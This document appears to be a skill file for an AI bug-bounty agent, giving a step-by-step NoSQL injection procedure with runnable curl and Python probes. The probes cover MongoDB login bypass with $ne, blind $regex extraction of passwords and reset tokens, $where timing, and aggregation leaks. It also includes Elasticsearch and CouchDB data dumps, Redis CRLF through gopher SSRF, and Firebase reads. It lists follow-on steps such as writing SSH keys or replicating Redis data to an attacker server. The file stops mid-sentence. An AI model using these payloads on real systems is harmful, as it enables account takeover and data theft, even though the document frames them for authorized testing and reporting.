---
name: nosql-injection
category: vulnerabilities
aliases: ["nosql-injection"]
description: Executable NoSQL injection procedure for MongoDB operator injection and query-object pollution that bypasses authentication, blind $regex extraction, $where and aggregation JavaScript, Elasticsearch DSL, CouchDB MapReduce, Redis CRLF and Firebase rules, with per-test curl and python3 probes, decision tree, false positives, evidence bar and platform handoff.
depends_on: [blind-oracle-harness]
---

# NoSQL Injection

NoSQL injection builds queries from unsanitized input using JSON operators, JavaScript
snippets, regex patterns, and protocol commands, not SQL tautologies. MongoDB dominates,
but the class covers Elasticsearch, CouchDB, Redis, DynamoDB, Firebase, and Cassandra; the common
payable pattern is an Express/Mongoose login accepting `{"$ne":""}` as a password, and chains reach
Critical through blind token extraction and admin feature abuse.

This file owns value-to-query reachability, the operator, the oracle, and the extraction loop. The
blind-oracle budget belongs to `blind-oracle-harness`, SQL to `sql-injection`, port reach to
`ssrf`, and post-write execution to `rce`.

## When this applies

- Users, sessions, tokens, tickets, or orders live in a document store and an endpoint forwards
  client input into the query.
- Login, registration, password reset, email verification, or token lookup accepts JSON or
  bracket-notation parameters.
- A list or search endpoint accepts a structured filter (`filter=`, `q=`, `query=`, `where=`), or a
  GraphQL resolver passes `filter`/`where` arguments through.
- An Elasticsearch or CouchDB port is reachable, the app forwards user JSON into a search body, or
  a Meteor app exposes `method.callAnon`.
## Mechanism: the assumption that breaks

| Mechanism | The assumption that breaks | What you can see |
|---|---|---|
| Query-object sink | "The body is a password string" | A JSON object where a scalar was expected (T2) |
| Operator substitution | "The comparison is equality" | `$ne`, `$gt`, `$regex` change the result (T2) |
| Bracket parsing (`qs`) | "Only the front end builds the query" | `?password[$ne]=x` becomes an object (T3) |
| Type coercion | "A hash compared to a hash is a hash" | Loose equality or `bcrypt.compare` on an object differs (T2) |
| Blind regex oracle | "A value can only be compared whole" | A per-character prefix predicate is stable (T5) |
| `$where` JavaScript | "The database cannot run code" | JS evaluation, sleep timing, boolean oracle (T7) |
| `$expr`/`$function` | "`$where` was removed so JS is gone" | MongoDB 4.4+ JS in an expression (T7) |
| Aggregation injection | "The pipeline is fixed code" | `$lookup`, `$out` from user input (T8) |
| Filter passthrough | "The endpoint renders three fields" | The query runs over the whole document (T9) |
| GraphQL argument sink | "The resolver validates inputs" | `where:` JSON reaches the ORM (T9) |
| Elasticsearch DSL | "The search layer is read-only" | A query override changes visibility (T10) |
| Search-index ACL desync | "The index is filtered per user" | Data from contexts the caller cannot reach (T10) |
| CouchDB MapReduce | "Views are developer-owned" | A temporary view runs JS (T11) |
| Redis CRLF | "The key is a string, not a stream" | A newline starts a second command (T12) |
| Firebase rules | "The API key is the security control" | The URL answers unauthenticated reads (T14) |
| Second-order sink | "The first parse site is the only site" | A stored value is queried later elsewhere (T13) |

## Ownership and boundary

This class owns three verdicts: whether the value reached a query document, which operator changed
the query, and which oracle reads the result. It does not own:

- SQL injection. A quote that changes a SQL parser is `sql-injection`, even when the endpoint also
  talks to Mongo.
- The blind extraction budget (`blind-oracle-harness`).
- The SSRF that reaches a Redis or Elasticsearch port (`ssrf`), the command set once a Redis
  connection is accepted (`redis-memcached-exposure`), and code execution after a file is planted
  (`rce`). A webshell drop is an RCE finding; this file proves the write primitive.
- Authentication semantics after a session is issued: a session invalid downstream is `auth-bypass`
  or `session-security`, not injection.
- Prototype pollution: when the operator only arrives through the prototype, the primitive is
  `prototype-pollution`.
## Attack surface

**Query-object sinks.** Login, signup, and token endpoints passing `req.body` into
`User.findOne()`; `.find()` fed from `req.query`; the Express `qs` parser turning
`?username[$ne]=x` into `{username:{$ne:"x"}}`; `lean()` queries with no schema cast, or models
with `strictQuery:false`; admin endpoints that build `$where` from user strings; GraphQL resolvers
passing arguments through as filters.

Meteor `method.callAnon` exposes server methods to unauthenticated callers: a public report
describes a chat platform's pre-auth password-policy method accepting an operator and leaking a
reset token. Password-reset and verification endpoints with a `findOne({token})` or
`findOne({email})` sink are the other class: a public report describes a CMS where blind MongoDB
injection in the reset-token lookup became account takeover.

**Request shapes.** JSON on login, register, or reset; form bodies with brackets
(`user[name]=x`, `password[$ne]=null`); GraphQL `filter`/`where`/`query` as free-form JSON; list
endpoints with `filter=`/`q=` carrying base64 or JSON; a `*.list` endpoint with a free-form `query`
(a public report describes a chat platform's `users.list` accepting raw MongoDB queries and
returning restricted fields); log and export importers that store client-supplied query fragments.

## Discovery signals

| Signal | Implies |
|---|---|
| `MongoError`, `MongooseError`, `CastError` in a body or trace | MongoDB, operator candidate |
| A 24-character hex `_id`, or a `connect.sid` cookie | MongoDB plus Express/Mongoose |
| Meteor DDP (`/sockjs/`, `method.callAnon`) | Meteor plus MongoDB, EJSON passes objects |
| query_shard_exception or `/_cat/indices` on 9200 | Elasticsearch DSL candidate |
| `{"error":...,"reason":...}` and `_all_dbs` on 5984 | CouchDB MapReduce candidate |
| `WRONGTYPE`, `ERR syntax error`, `-NOAUTH` through SSRF | Redis protocol, CRLF candidate |
| `firebaseio.com`, `firestore.googleapis.com` in JS or an APK | Firebase rules |
| JSON content type on an auth endpoint | An object reaches the query |
| `filter=`/`q=`/`query=` accepting JSON or base64 | Direct query passthrough |
| GraphQL `filter`/`where` as free-form JSON | Resolver passes args to the query |
| Error bodies that differ between match and non-match | An error-based oracle exists |

## Parser model: how a string becomes a query document

Three parsers decide whether a payload reaches the database.

1. **Body parser.** `application/json` builds nested objects natively. A form body builds them only
   with the extended `qs` parser; `express.urlencoded({extended:false})` uses the query-string
   parser, so a bracket payload arrives as a literal key.
2. **Object mapper.** Mongoose casts to the schema type when strict: a `String` field receiving
   `{$ne:null}` becomes `"[object Object]"` and the injection dies. A raw collection query,
   `strictQuery:false`, or a spread of `req.body` keeps the object.
3. **Driver.** Operators resolve at execution. A `$` key stripped by middleware never arrives; a
   `$` key reconstructed from encoding or nesting does.

A handler doing `User.findOne({username:req.query.username, password:req.query.password})` receives
an object for `password` when the client sends `?username=admin&password[$ne]=x`. Confirm these
defences before claiming the bug: `express-mongo-sanitize`, a schema cast, an explicit `String()`
conversion, and `express.urlencoded({extended:false})`.

Transport and filter bypass pairs, cheapest first:

| From | To | Why it works |
|---|---|---|
| `username=admin&password=test` | `{"username":"admin","password":{"$ne":null}}` | JSON builds nested objects natively |
| `password=test` | `password[$ne]=null` | The `qs` parser builds objects from brackets |
| `password[$ne]=null` (blocked) | `password[%24ne]=null` | Percent-encoding is decoded before the query |
| `%24ne` (blocked) | `%2524ne` | A second decode layer restores `$ne` |
| `{"password":"test"}` | `{"password":["test"]}` | Loose equality coerces; `bcrypt.compare` can fail open |
| Literal `$` stripped | `{"field":{"$eq":{"$ne":""}}}` | A shallow filter inspects only the first level |
| `$regex` blocked | `$where` with `/regex/.test()` | `$where` is JS evaluation, not an operator |

Two bypasses sit outside the table: a login rate limit is bypassed by moving the oracle to a
sibling endpoint that shares the database (search, verify, password-policy); a type guard on the
field falls only to a separate prototype-pollution primitive.

Deep equal bypass: after the lookup some apps compare `user.password === req.body.password`, or
pass the body value to a helper. Send a one-element array. An object compared to a string is false,
but an array can coerce under `==`, and a thrown type error in the auth handler frequently lands in
a catch block that issues the session; the tell is a 500 on the object where the string payload
returns 401.

## MongoDB operator matrix

| Operator | Payload | Context | Impact |
|---|---|---|---|
| `$ne` | `{"password":{"$ne":null}}` | Auth bypass, any-match | Log in as the first matching user |
| `$gt` | `{"password":{"$gt":""}}` | String comparison | Match any non-empty stored value |
| `$regex` | `{"token":{"$regex":"^a"}}` | Blind extraction | Extract tokens and hashes per character |
| `$where` | `{"$where":"this.password.match(/^a/)"}` | Server-side JS | Boolean oracle, sleep timing, historical driver RCE |
| `$exists` | `{"apiKey":{"$exists":true}}` | Field existence | Enumerate populated fields |
| `$type` | `{"password":{"$type":2}}` | BSON type filter (2 is string) | Bypass type checks |
| `$or` | `{"$or":[{"role":"admin"},{"role":"root"}]}` | Query restructuring | Escape a fixed AND chain |
| `$and` | `{"$and":[{"age":{"$gt":0}},{"role":"admin"}]}` | Compound condition | Precise targeting |
| `$nin` | `{"role":{"$nin":[]}}` | Not-in an empty set | Match everything |
| `$elemMatch` | `{"tags":{"$elemMatch":{"$regex":"admin"}}}` | Array field | Probe array contents per character |
| `$function` | `{"$expr":{"$function":{"body":"function(){return true}","args":[],"lang":"js"}}}` | MongoDB 4.4+ JS | Same power as `$where` |
| `$accumulator` | `$group` with a custom JS accumulator | Aggregation | Server-side JS inside a pipeline |
| `$lookup` | `{"$lookup":{"from":"users","pipeline":[],"as":"leak"}}` | Aggregation | Read any collection the app role can access |
| `$out`, `$merge` | `{"$out":"attacker_collection"}` | Write stage | Overwrite a collection; destructive, never in a live PoC |

Always-true values: `{"$ne":null}`, `{"$ne":""}`, `{"$gt":""}`, `{"$regex":".*"}`,
`{"$exists":true}`, `{"$in":["a","b"]}`, `{"$nin":[]}`.

## Decision tree

```text
Fingerprint result?
|
+- MongoDB or Mongoose, JSON accepted on an auth or token endpoint
|  +- {"password":{"$ne":null}} with the victim username
|  |  +- Session or 200 difference --> validate the session (T4)
|  |  |     +- Session valid --> ATO; extend to the reset-token chain (T13)
|  |  |     +- Session invalid --> response difference, not a bypass
|  |  +- Same response as the literal string
|  |        +- Try form brackets, %24, %2524, content-type switch (T3)
|  |        +- Still identical --> stop here, try the token and list sinks
|  +- Operator accepted, but you need data, not a session
|     +- Boolean difference --> regex extraction (T5, T6)
|     +- No visible difference --> $where or $expr timing (T7)
|     +- Both blind --> a sibling endpoint with the same DB (T9)
|
+- List, search, or GraphQL endpoint with a structured filter
|  +- Operator on a field that is not rendered
|     +- Count or order changes --> blind oracle over hidden fields
|     +- Query rejected --> the filter is a whitelist; move on
|
+- Elasticsearch answers
|  +- Search body is client-controlled --> override the query (T10)
|  +- Index holds another tenant's data --> ACL desync, no injection needed
|
+- CouchDB answers or a design doc is writable --> MapReduce injection (T11)
+- Redis reachable through a fetch primitive --> gopher CRLF (T12), read-only commands
+- Firebase URL answers unauthenticated --> rules finding (T14)
+- Nothing in the stack is NoSQL --> wrong class; return to `sql-injection` or `api-recon`
```
## Test 1: fingerprint, baseline and transport reachability

One baseline with a literal value, one control with a known-wrong value, then the payload. Diff
`status`, `len`, `sha256`, `Location`, and cookie names, never a lone 200; keep the bodies so the
pair can be attached to the finding later.

```bash
BASE=https://target.tld
curl -sS -D /tmp/nosql_h.txt -o /tmp/nosql_b.json \
  -X POST "$BASE/api/auth/login" -H 'Content-Type: application/json' \
  --data '{"username":"nosql_probe_1","password":"nosql_probe_1"}'
grep -iE 'set-cookie|x-powered-by|server|content-type' /tmp/nosql_h.txt
head -c 600 /tmp/nosql_b.json; echo
curl -sS --max-time 5 "https://project.firebaseio.com/.json?shallow=true"
```

Read the body for `CastError`, `MongoError`, a 24-character hex `_id`, and the cookie name. Gate: a
recorded normal response plus a stack identification. Record the error-path behaviour too: a
rejection that differs between a malformed value and a valid one is a usable oracle later, because
code that validates a value must first handle it.

## Test 2: JSON operator injection on the auth field

```bash
BASE=https://target.tld
curl -sS -o /tmp/c1.json -w '%{http_code} %{size_download} %{redirect_url}\n' \
  -X POST "$BASE/api/auth/login" -H 'Content-Type: application/json' \
  --data '{"username":"alice","password":"wrong-password"}'
curl -sS -D /tmp/c2.h -o /tmp/c2.json -w '%{http_code} %{size_download} %{redirect_url}\n' \
  -X POST "$BASE/api/auth/login" -H 'Content-Type: application/json' \
  --data '{"username":"alice","password":{"$ne":null}}'
grep -i 'set-cookie\|location' /tmp/c2.h
for P in '{"$ne":null}' '{"$gt":""}' '{"$regex":".*"}' '{"$exists":true}'; do
  printf '%s ' "$P"
  curl -sS -o /dev/null -w '%{http_code} %{size_download}\n' -X POST "$BASE/api/auth/login" \
    -H 'Content-Type: application/json' --data "{\"username\":\"alice\",\"password\":$P}"
done
```

The username side probes enumeration rather than a session:
`{"username":{"$regex":"^adm"},"password":{"$ne":null}}`. Gate: the payload differs from both the
literal-wrong and empty-password controls. A 500 on the object with a 401 on the string is a lead,
not a finding; validate in Test 4.

## Test 3: bracket notation, encoding and content-type switching

```bash
BASE=https://target.tld
curl -sS -D /tmp/b1.h -o /tmp/b1.json -w '%{http_code} %{size_download}\n' \
  -X POST "$BASE/api/auth/login" -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'username=alice' --data-urlencode 'password[$ne]=null'
curl -sS -o /tmp/b2.json -w '%{http_code} %{size_download}\n' \
  -X POST "$BASE/api/auth/login" -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'username=alice&password[%24ne]=null'
```

Repeat with `password[%2524ne]=null` when a first decode layer restores the operator. Gate: at
least one transport is not equivalent to the literal string. Record which content type the bug
needs; a report that omits the header is not reproducible.

## Test 4: session validity and privilege proof

A cookie from Test 2 is a hypothesis until it authenticates.

```bash
BASE=https://target.tld
rm -f /tmp/nosql_jar.txt
curl -sS -c /tmp/nosql_jar.txt -o /dev/null -w 'login %{http_code}\n' \
  -X POST "$BASE/api/auth/login" -H 'Content-Type: application/json' \
  --data '{"username":"alice","password":{"$ne":null}}'
grep -v '^#' /tmp/nosql_jar.txt
curl -sS -b /tmp/nosql_jar.txt "$BASE/api/me" | head -c 400; echo
curl -sS -b /tmp/nosql_jar.txt -o /tmp/admin.html -w 'admin %{http_code} %{size_download}\n' "$BASE/admin/users"
```

The proof needs three states: the literal login fails, the operator login issues a session, and
that session reads a privileged resource as another identity. A 200 with a login-page body is a
redirect in disguise.

## Test 5: blind regex extraction

Calibrate before the loop. If the first two observations are identical, stop and go to Test 7.

```python
import json, sys, urllib.request
BASE, PATH = "https://target.tld", "/api/auth/login"
CHARS = "abcdefghijklmnopqrstuvwxyz0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ_-"

def observe(prefix, user="alice"):
    body = {"username": user, "password": {"$regex": "^" + prefix}}
    req = urllib.request.Request(BASE + PATH, data=json.dumps(body).encode(),
                                 method="POST", headers={"Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            raw = r.read(4000)
            return r.status, len(raw), bool(r.headers.get("Set-Cookie"))
    except urllib.error.HTTPError as e:
        return e.code, len(e.read(4000)), False

miss = observe("zzzzzz")
if observe("") == miss:
    print("no differential; use timing or a sibling endpoint"); sys.exit(1)
known = ""
for _ in range(128):
    for ch in CHARS:
        if observe(known + ch) != miss:
            known += ch; print("prefix", known, flush=True); break
    else:
        break
print("recovered", known)
```

Escape regex metacharacters in the known prefix (`.` `*` `+` `?` `(` `)` `[` `]` `{` `}` `^` `$`
`|` `\`). Confirm the recovered value with a second oracle, for example an exact-match `$eq` or a
login with the recovered value.

## Test 6: length probing and binary search

```python
#!/usr/bin/env python3
"""Length oracle and character-class binary search on a calibrated prefix oracle."""
def length(ok, limit=128):
    for n in range(1, limit + 1):
        if ok("^.{%d}$" % n):
            return n

def char_at(ok, prefix, alphabet):
    lo, hi = 0, len(alphabet) - 1
    while lo < hi:
        mid = (lo + hi) // 2
        if ok("^" + prefix + "[" + alphabet[lo:mid + 1] + "]"):
            hi = mid
        else:
            lo = mid + 1
    return alphabet[lo]
```

`ok` is the calibrated differential from Test 5. Use `$options:"i"` for case folding, and remember
that `.` does not match a newline, so a token with embedded newlines needs `[\s\S]`. The loop cost
and stopping rule are owned by `blind-oracle-harness`.

## Test 7: `$where`, `$expr` and `$function`

```bash
BASE=https://target.tld
curl -sS -o /tmp/w1.json -w '%{http_code} %{time_total}\n' \
  -X POST "$BASE/api/products/search" -H 'Content-Type: application/json' \
  --data '{"$where":"this.name.length > 0"}'
curl -sS -o /tmp/w2.json -w '%{http_code} %{time_total}\n' \
  -X POST "$BASE/api/products/search" -H 'Content-Type: application/json' \
  --data '{"$where":"this.name == \"no-such-product\""}'
```

Median-of-five timing, because one fast response decides nothing:

```python
import json, statistics, time, urllib.request
BASE, PATH = "https://target.tld", "/api/products/search"

def timed(payload, n=5):
    out = []
    for _ in range(n):
        req = urllib.request.Request(BASE + PATH, data=json.dumps(payload).encode(),
                                     method="POST", headers={"Content-Type": "application/json"})
        start = time.monotonic()
        try: urllib.request.urlopen(req, timeout=30).read(200)
        except Exception: pass
        out.append(time.monotonic() - start)
    return statistics.median(out)

match = timed({"$where": "if (this.name == 'admin') { sleep(2000) }; return true"})
miss = timed({"$where": "if (this.name == 'zz-not-here') { sleep(2000) }; return true"})
print("match", round(match, 3), "miss", round(miss, 3), "delta", round(match - miss, 3))
```

`$function` is the MongoDB 4.4+ replacement:
`{"$expr":{"$function":{"body":"function(){return this.role=='admin'}","args":["$$ROOT"],"lang":"js"}}}`.
Gate: truthiness or timing moves with a predicate you control. A constant-true body that parses is
a fingerprint, not impact; a delta under about 1.5 seconds on a 2-second sleep is noise.

## Test 8: aggregation pipeline injection

```bash
curl -sS -o /tmp/agg1.json -w '%{http_code}\n' \
  -X POST "https://target.tld/api/reports/aggregate" -H 'Content-Type: application/json' \
  --data '{"pipeline":[{"$match":{"tenant":"current"}},{"$lookup":{"from":"users","pipeline":[],"as":"leak"}},{"$project":{"leak":1}}]}'
head -c 800 /tmp/agg1.json; echo
```

Test the stage allowlist with `$match` alone: if it is rejected, the pipeline is not
client-controlled and the test is over. `$lookup` and `$graphLookup` join another collection,
`$group` with `$accumulator` runs JS, and `$out` or `$merge` writes. Never send `$out` or `$merge`
to a production target: the write is destructive.

## Test 9: filter passthrough, list endpoints and GraphQL arguments

A list endpoint that renders three fields is still an oracle over the whole document.

```bash
BASE=https://target.tld
curl -sS -G "$BASE/api/orders" --data-urlencode 'filter={"user.email":{"$ne":null}}' | head -c 500; echo
curl -sS -G "$BASE/api/orders" --data-urlencode "filter=$(printf '%s' '{"role":{"$ne":"user"}}' | base64)" | head -c 500; echo
curl -sS -X POST "$BASE/graphql" -H 'Content-Type: application/json' -b /tmp/nosql_jar.txt \
  --data '{"query":"query($w: JSON){ orders(where:$w){ id total user { email } } }","variables":{"w":{"user":{"email":{"$regex":"^a"}}}}}' \
  | head -c 800; echo
```

A schema that types the filter as `JSON` or `String` and hands it to the model is the sink. Gate: the operator changes the result set while the
rendered fields stay restricted; that is a blind oracle, reportable when the hidden field is
sensitive.

## Test 10: Elasticsearch DSL injection and index ACL desync

```bash
ES=http://target.tld:9200
curl -sS "$ES/_cat/indices?v" | head -20
curl -sS -X POST "$ES/orders/_search?size=5" -H 'Content-Type: application/json' \
  -d '{"query":{"query_string":{"query":"role:admin OR password:*"}}}' | head -c 800; echo
curl -sS -X POST "$ES/orders/_search?size=2" -H 'Content-Type: application/json' \
  -d '{"_source":["password","apiKey","secret"],"query":{"match_all":{}}}' | head -c 800; echo
curl -sS -X POST "$ES/orders/_search?size=1" -H 'Content-Type: application/json' \
  -d '{"script_fields":{"x":{"script":{"source":"doc[\"password\"].value","lang":"painless"}}}}' | head -c 600; echo
```

Body injection changes the query. Index ACL desync returns data the caller could never see even
with a well-formed query: the index holds documents from contexts the user cannot reach, and
query-time filtering at document, field, or substring level decides what comes back. Test by
searching for terms that exist only in a context you cannot open: a project name from a shared
link, a deleted ticket, an exported record. `script_fields`, `_source` includes, and `terms`
aggregations over a field the UI never renders are the cheapest probes. Gate: a document outside
your tenant. A query-string parse error is a fingerprint, not a finding.

## Test 11: CouchDB MapReduce and design documents

```bash
COUCH=http://target.tld:5984
curl -sS "$COUCH/_all_dbs"
curl -sS "$COUCH/appdb/_all_docs?limit=3&include_docs=true" | head -c 600; echo
curl -sS -X POST "$COUCH/appdb/_temp_view" -H 'Content-Type: application/json' \
  -d '{"map":"function(doc){ if(doc.password){ emit(doc._id, doc.password) } }"}' | head -c 600; echo
```

Modern CouchDB forbids a temporary view by default. Design-document injection through a write to
`/db/_design/<name>` is still possible when the application's authorization lets a user write a
document. CVE-2017-12635 is a duplicate-JSON-key parser disagreement: validators read the last
duplicate `roles` value and the authoritative parser the first, so a body with two `roles` keys
becomes admin on unpatched installs. Gate: a view executes or a design document is writable;
`_all_docs` returning data is an exposure finding, not injection.

## Test 12: Redis CRLF through a raw protocol or an SSRF primitive

```bash
redis-cli -h target.tld -p 6379 PING            # authorized hosts only
P='gopher://127.0.0.1:6379/_%2A1%0D%0A%24%34%0D%0APING%0D%0A%2A1%0D%0A%24%34%0D%0AINFO%0D%0A'
curl -sS -G "https://target.tld/api/fetch" --data-urlencode "url=$P" | head -c 400; echo
```

Read-only proof first: `PING`, `INFO server`, `CONFIG GET dir`, `DBSIZE`, `KEYS` with a narrow
pattern. The command set once a connection is accepted:

- `CONFIG SET dir` plus `SAVE` writes a file into a webroot or a cron directory.
- `REPLICAOF` or `SLAVEOF` replicates the dataset to an attacker-controlled server.
- `MODULE LOAD` on an old Redis; SSH key injection through `CONFIG SET dir /root/.ssh` plus
  `CONFIG SET dbfilename authorized_keys` and `SAVE`.
- Queue poisoning with marshal-serialized gadgets in Sidekiq or Resque, and cache poisoning with
  serialized objects that execute on deserialization. A public report describes a GitLab import path
  reaching Redis through a type-confused object and ending in code execution; another describes
  JSON deserialization from a Redis-backed cache.

Gate: a command the target did not send executes and its reply is observable. An SSRF that returns
an empty body to `gopher://` proves nothing until `PING` responds or `INFO` leaks.

## Test 13: reset-token and verification endpoints

```bash
BASE=https://target.tld
curl -sS -X POST "$BASE/api/auth/forgot-password" -H 'Content-Type: application/json' \
  --data '{"email":{"$regex":"^victim@example"}}' -o /tmp/fp.json -w '%{http_code}\n'
curl -sS -X POST "$BASE/api/auth/verify" -H 'Content-Type: application/json' \
  --data '{"token":{"$regex":"^a"}}' -o /tmp/v1.json -w '%{http_code} %{size_download}\n'
curl -sS -X POST "$BASE/api/auth/verify" -H 'Content-Type: application/json' \
  --data '{"token":{"$regex":"^zzzz"}}' -o /tmp/v2.json -w '%{http_code} %{size_download}\n'
```

User enumeration is the cheap first step and is payable on its own when the program treats it as in
scope. The higher-value path is full token extraction followed by the normal reset: account
takeover without the victim's cooperation. Do not request a second reset in the same minute; a
locked account ends the test.

## Test 14: Firebase rules and Firestore REST

```bash
curl -sS "https://project-id.firebaseio.com/.json?shallow=true" | head -c 600; echo
curl -sS "https://project-id.firebaseio.com/users.json?limitToFirst=2" | head -c 800; echo
curl -sS "https://firestore.googleapis.com/v1/projects/project-id/databases/(default)/documents/users?pageSize=3" | head -c 800; echo
```

Extract the database URL from `google-services.json` in an APK or `GoogleService-Info.plist` in an
IPA. The client API key is not the security control; the rules are. A `.read` of `true` is a
data-exposure finding, and a `.write` of `true` is a stored-data injection path into every consumer.
A public report describes an app whose RTDB URL answered unauthenticated reads, which is the shape
to look for. Gate: data returned without a token, or a write that is readable back.

## Deployment matrix

| Database | Injection vector | Blind technique | Exfiltration |
|---|---|---|---|
| MongoDB | `$ne`/`$regex`/`$where` via JSON or brackets | `$regex` per character, `$where` sleep, differential | `$lookup` cross-collection, `$regex` extraction, `$out` to a writable collection |
| Elasticsearch | Search-body override, `script_fields` Painless | Expensive `fuzziness:AUTO`, `_source` inclusion | `_source` includes, script fields, `_search/scroll` |
| Redis | CRLF in a raw stream, SSRF through gopher | `CONFIG SET` plus `SAVE` confirms write access | `REPLICAOF` exfiltrates the dataset, `CONFIG SET dir` plus `SAVE` writes a file |
| CouchDB | `_temp_view` MapReduce, design-document PUT | `_all_docs?include_docs=true` | MapReduce emit of fields, `_changes` feed |
| DynamoDB, Cassandra | Condition expression through `FilterExpression`; CQL in concatenated queries | Conditional check response; time-based through `USING TIMESTAMP` | `attribute_exists` schema probing; `system_schema.tables` then `SELECT *` |
| Firebase RTDB, Firestore | `.json` endpoint with public `.read`; REST query injection | `GET /.json` returns data; collection listing | `shallow=true` enumeration; list a collection through the REST documents endpoint |

## Validation

1. The exact request and response pair, with the `Content-Type` header, because the bug often
   depends on it.
2. Impact: the admin session and a privileged page it reaches, a leaked hash, or a recovered token
   used to reset a password.
3. Reproducibility: two or three runs with the same payload. A one-off 200 is not reproducible.
4. Stack fingerprint: the error body, the `_id` format, or the cookie name that proves the store.
5. For blind extraction, one character confirmed by a second oracle, plus the final value used
   against the real flow.
6. For an auth bypass, the identity of the account you became, from a profile endpoint, not
   inferred from the login response.

## False positives

- The endpoint accepts an object but casts with `String()` before the query.
- `express-mongo-sanitize` or `mongo-sanitize` strips `$` and `.`, so the payload reaches a literal
  field and changes nothing.
- A strict Mongoose model coerces the operator to `"[object Object]"`.
- Login returns success but the session is invalid downstream; that is a response difference.
- Elasticsearch answers a query override only on caller-scoped indexes; a well-formed query with
  the same result is the control.
- Meteor `check(param, String)` throws a validation error that looks like a parser error.
- The "leak" is your own record. Test with two identities and treat your own data as the control.
- A 500 from an object payload is a handler type error, not proof the query ran; compare with a 500
  you can also trigger with a malformed scalar.

## Chain to impact

| Chain | Steps | Severity | Payable because |
|---|---|---|---|
| Operator to auth bypass | `$ne` on the login field to a session | Critical | A clean JSON payload yields an admin session |
| Blind extraction to ATO | `$regex` on a reset token, then the reset | Critical | Extraction plus the normal flow, no second bug |
| Bypass to admin feature to RCE | Admin session, then a webhook or script feature | Critical | The feature is a documented product capability |
| Enumeration to targeted takeover | `$regex` on email, then a reset against it | High | Enumeration alone is Low; the takeover is not |
| Cross-collection exfiltration | `$lookup` with a user-controlled `from` | High | Data from a collection the caller cannot reach |
| Denial of service | Catastrophic regex backtracking, `$where` loop | Medium | Measured impact and a stopping condition |
| SSRF to Redis CRLF to RCE | A fetch primitive, gopher, a webshell or `REPLICAOF` | Critical | The write is proven, not just the SSRF |
| Search-index ACL desync | A query for another tenant's terms | High | The document is from a context you cannot open |

A write is stronger than a read: an operator that changes another account's password, role, or
email is a takeover primitive even when it returns nothing.

## Evidence bar

1. The raw request with headers and the raw response, for the control and for the payload.
2. A second account or role that shows the data or session is not yours.
3. The stack fingerprint: the error body, the ObjectID, or the cookie that names the store.
4. The exact operator and the transport, reproducible from the report alone.
5. Identity proof for an auth bypass: a profile or admin endpoint under the obtained session.
6. For extraction, the recovered value (masked if live) and the step that used it.
7. For a write, the before and after state read back from the application.

Not evidence: a model claim, a scanner string, a 200 on a login page, your own record, a payload
that errors, or a query-string parse error on an instance you cannot read.

Pushback and the answer:

- "Users cannot actually log in as admin." Show the session cookie and an admin-only endpoint.
- "It is just the default `qs` parser." The app still passes user input into `findOne`; sanitize
  (`express-mongo-sanitize`) or cast.
- "A rate limit prevents extraction." Show any leak: one character, username enumeration, or the
  existence of an admin account.
- "We require 2FA." 2FA is bypassed when `findOne({username:{$ne:null}})` returns `user[0]` and the
  handler checks `if(user){issue_session}`; a hash comparison after the lookup often short-circuits
  favorably on the type mismatch.

## Platform execution path

1. `chain-building` with `vulnclass="nosql-injection"` for the chain skeleton and the proof bar.
2. `program_intel` with `action="scope"`, `platform` (`hackerone` or `bugcrowd`) and `handle` to
   confirm the host and class are in scope; `action="detail"` when severity is contested.
3. `traffic_search` with `host`, `contains` (`login`, `reset`, `/graphql`) and `body_contains`
   (`password`, `token`, `$ne`) to reuse the request that reached the sink; `traffic_get` with the
   row `id` for the raw pair; `traffic_blob` with `hash` when truncated.
4. `obsidra_test_account` with `action="plan"` then `action="register"` (`max_accounts=2`) when the
   sink is authenticated: one identity for the control, one for the principal the extraction
   proves; `reveal=true` only for the control credential.
5. `oob_create` with a `purpose` and short `ttl_minutes` for a blind or OOB probe (Redis through
   SSRF, an Elasticsearch webhook, a DNS-only channel); read `configured` first, embed `url` or
   `token.host_hint`, then `oob_hits` with `token`, `after_id`, `wait_seconds`.
6. `record_fact` per verdict: `summary` the conclusion, `detail` the matrix row and payloads,
   `evidence` the one-line observed response, `confidence` `observed` or `inferred`; record
   negatives with the test that would change them.
7. `report_finding` with `vulnclass="nosql-injection"`, `name` as a title (class plus endpoint and
   parameter, at most 96 characters), `severity`, `summary`, `evidence` (control pair and
   extraction log), `description`, `impact` and `remediation`.
8. `bind_finding_traffic` with the standalone `finding_id` and `traffic_refs` roles `baseline`,
   `proof`, `verification` or `supporting`; then `get_finding_traffic` for the latest version and
   `update_finding_report` with the version actually read.
9. `honeypot_check` before a long extraction; `prove_goal` or `goal_met` only when the chain reaches
   data or a session.
## Corpus basis

| Id | What it establishes here |
|---|---|
| `synack-014` | A server-evaluated filter grammar that is never restricted becomes a data selector: drop the clauses the client kept, substitute the operator, widen the result set. Test 9 and the rule that your own record is the control. |
| `vendor-015` | Sanitising known keys and spreading the rest hands unknown operators to the ORM; an operator on a token prefix becomes a character-at-a-time oracle, then ATO. The architecture of T5 and T13. |
| `vendor-030` | When knowledge of an identifier is the only enforcement, the identifier is a bearer token; a list-endpoint object read is a finding even when the ID is unguessable. |
| `synack-024` | Filter asymmetry is exploitable one encoding at a time, and the cache key decides which parameter is worth injecting. Method behind T3. |
| `given-004` | Code that decides whether to trust a value must first handle it, so a rejection can be a success notification. Why T1 records error paths. |
| `synack-020` | A filter at one parse site does not protect a second parse site, and stored data must be retrievable. The basis of T13. |
| `synack-041` | A datastore HTTP port can be an evaluator: reflected tokens and engine errors mean the query string is interpreted. The Elasticsearch gate in T10. |
| `synack-057` | A structured field validated for structure and never for content is an injection carrier. Why T3 tries three transports first. |
| `synack-017` | Authentication bypass by degenerate values: empty, null and array values skip a check. Informs T2. |
| `vendor-026` | A deferred "probably not exploitable" is not judgement unless it states the test that would change the verdict. The standard for a negative. |

## Disclosed anchors

- CWE-943: Improper Neutralization of Special Elements in Data Query Logic.
- CWE-1321: prototype pollution, when the operator is planted through the prototype.
- MongoDB manual: `$where` evaluates JavaScript on the server, is deprecated, and is restricted by
  default in current versions.
- Elasticsearch documentation: inline scripting is disabled by default; `_source` filtering decides what a search returns.

## Failure modes and stop rules

- **Cast or sanitizer is correct.** The payload reaches a literal string. Stop on that endpoint.
- **A WAF answers every operator.** Test the encoded form in a body field; a 403 from the edge is
  not an app verdict.
- **Responses are identical across payloads.** No oracle here. Try a sibling endpoint, then stop.
- **Rate limit or lockout.** A locked account ends the test and creates a support ticket against
